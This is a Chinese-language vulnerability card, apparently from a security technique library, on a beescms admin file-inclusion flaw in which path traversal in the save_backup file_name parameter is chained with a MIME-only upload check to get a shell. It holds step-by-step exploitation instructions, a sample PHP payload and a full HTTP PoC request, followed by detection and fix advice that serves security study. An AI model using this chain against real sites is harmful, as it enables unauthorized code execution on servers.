---
id: web-php-file-inclusion-beescms-admin-channel-save-backup-filename-traversal
title: beescms 后台 admin_channel.php save_backup：file_name 穿越 + 自动补 .php，include 包含任意 PHP 文件（配合上传 getshell）
type: scenario
domain: web
path: web/php/file-inclusion
technique: backup-filename-traversal-include-php
aliases:
- beescms 文件包含
- save_backup 包含
- file_name ../phpinfo
- 备份导入 LFI
- 后台导入字段文件包含
tags:
- php
- file-inclusion
- path-traversal
- include
- backend
- cms
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T01:54:16+08:00'
  notes: 已对照原文与图43-51核对：save_backup 以 DATA_PATH.'backup/'..'.php' 拼接后 include，file_name=../phpinfo 成功包含 phpinfo；上传链由 upload.php 仅校验 MIME 且保留原始扩展名（图43-46）支撑；原稿引用不存在的上传卡，已改为 [[web-generic-file-upload-content-type-trust-bypass]]；未复跑。
---

## 一句话结论

beescms 后台 `admin/admin_channel.php?action=save_backup` 用 `$file_path = DATA_PATH.'backup/'.$file_name.'.php'` 拼接后只判断 `file_exists()` 就 `include($file_path)`；`file_name` 未过滤 `../`，攻击者提前在可达目录放置（或经同 CMS 的上传接口落地）一个 PHP 文件，即可穿越 `data/backup/` 目录把它包含执行，形成后台 getshell。

## 原理

- 代码形态：`$file_name = $_POST['file_name']; if(empty($file_name)){...} $file_path = DATA_PATH.'backup/'.$file_name.'.php'; if(!file_exists($file_path)){ msg('不存在导入文件...'); } include($file_path);`。
- 路径拼接后没有 `basename()`、没有 `realpath()` 前缀校验；`..` 在文件系统中正常解析，`file_name=../phpinfo` 会得到 `DATA_PATH.'backup/../phpinfo.php'`，即 `DATA_PATH.'phpinfo.php'`，多写几个 `../` 可以继续向上逃出 `data/` 目录。
- 后缀被代码固定追加 `.php`：目标必须是一个 PHP 文件（自身文件名以 `.php` 结尾），因此这不是任意文件读取，而是「包含并执行任意 PHP 文件」；只要攻击者能让某个 `.php` 文件落到 Web 进程可读的路径，包含它就等于执行。
- 与同 CMS 的上传缺陷组合可形成完整链：`admin/upload.php` 只校验 multipart 的 `Content-Type`（可改为 `image/jpeg`），保存时保留原始扩展名并把文件放到 `<root>/upload/img/<随机名>.php`；把 `file_name` 设为 `../../upload/img/<随机名>`，最终路径 `data/backup/../../upload/img/<随机名>.php` 恰好指向上传的脚本，`include` 即执行。
- `check_purview('field_del')` 只限制后台权限点，不限制路径；正常功能「导入模型字段」的说明也明确要求把文件放到 `data/backup/` 下，说明开发者只按正常路径设计，未考虑穿越。

## 触发条件

- 攻击者持有后台会话且具备 `field_del` 权限（默认超级管理员满足）。
- `admin_channel.php` 的 `save_backup` 分支可访问；`file_exists` 判断可通过（目标 PHP 文件已存在）。
- 目标 PHP 文件内容可被攻击者控制（上传接口、模板编辑、日志投毒、会话文件等任一写文件原语），或目标本身就是可泄露信息的现有 PHP 文件（如 `phpinfo`）。
- 文件系统允许 `..` 穿越（默认允许；`open_basedir` 会限制到指定目录集）。

## 利用步骤

1. 先用上传接口落地 PHP：向 `/admin/upload.php` 上传 `logs.php`（内容如 `<?php echo "pwn"; phpinfo(); ?>`），把 multipart 中的 `Content-Type` 改为 `image/jpeg`，其余类型字段按正常图片上传填写。
2. 从响应中取出落地相对路径，例如 `img/20221214133006933.php`，得到绝对相对路径 `upload/img/20221214133006933.php`。
3. 构造 `save_backup` 请求：`file_name=../../upload/img/20221214133006933`（末尾不要带 `.php`，代码会自动补），`channel_id` 填任意合法栏目（如 `2`），`action=save_backup`，`submit=确定`，提交到 `/admin/admin_channel.php?nav=main&admin_p_nav=main_info`。
4. 若页面渲染出上传脚本的输出（`pwn`/phpinfo），说明包含成功；若脚本是 webshell，则后续直接以该执行上下文操作。
5. 没有上传原语时，可先在同 CMS 的模板编辑处写 PHP（模板文件为 `.html` 时 include 不执行，需写到 `.php` 路径），或利用其它任意文件写功能把 PHP 放到 `data/` 上层。

## PoC

```http
POST /admin/admin_channel.php?nav=main&admin_p_nav=main_info HTTP/1.1
Host: target
Cookie: PHPSESSID=<admin session>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryX

------WebKitFormBoundaryX
Content-Disposition: form-data; name="file_name"

../phpinfo
------WebKitFormBoundaryX
Content-Disposition: form-data; name="channel_id"

2
------WebKitFormBoundaryX
Content-Disposition: form-data; name="action"

save_backup
------WebKitFormBoundaryX
Content-Disposition: form-data; name="submit"

确定
------WebKitFormBoundaryX--
```

```text
# 目标 data/phpinfo.php 存在时，响应中渲染 phpinfo 页面
# 配合上传链：file_name=../../upload/img/20221214133006933
```

## 变体与关联

- 变体：Windows 下尝试 `..\\..\\`；过滤只处理 `/` 时可绕。
- 变体：目标 PHP 文件也可来自日志（若可控制日志路径/内容）、`/tmp` 临时文件或 `data/` 下缓存文件；只要能写入 `<?php ... ?>` 且后缀可满足 `.php`。
- 关联：本 CMS 的上传接口只校验 multipart Content-Type、保留原始扩展名，属于 [[web-generic-file-upload-content-type-trust-bypass]] 的通用形态，可提供 PHP 落地原语与本卡组合成完整 RCE 链；[[web-php-file-inclusion-manage-file-param-wfuzz-traversal]] 是「后台 file 参数穿越包含」的同类形态。
- 边界：`file_name` 经 `basename()` 或白名单后缀校验、`include` 改为读取固定目录文件、上传目录不可写/不可读、`open_basedir` 限制到 `data/` 与 `upload/` 之外时链断。

## 检测与防御

- 检测：`save_backup` 请求的 `file_name` 含 `../`、`..\\`、多级路径；包含后响应出现非预期 PHP 输出；同一会话先上传 PHP 再调用导入字段。
- 修复：`file_name` 只允许 `[A-Za-z0-9_-]+`，拼接后 `realpath()` 校验仍位于 `DATA_PATH.'backup/'`；或改为从数据库中的备份记录选择文件。
- 加固：上传目录与包含目录隔离，上传目录禁止脚本执行；`open_basedir` 限定目录；后台导入功能加二次确认与审计日志。
